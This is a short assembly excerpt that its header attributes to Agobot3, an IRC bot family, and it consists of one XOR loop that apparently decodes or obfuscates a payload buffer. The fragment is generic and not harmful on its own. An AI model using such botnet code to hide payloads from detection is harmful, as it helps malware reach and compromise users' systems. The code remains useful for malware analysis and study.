; Agobot3 - a modular IRC bot for Win32 / Linux
; Copyright (c) 2004 Ago and the Agobot team
BITS 32
ORG 0x0
xor_loop:
	xor dword [esi+edx], eax
	add edx, 0x4
	cmp edx, ecx
	jl xor_loop
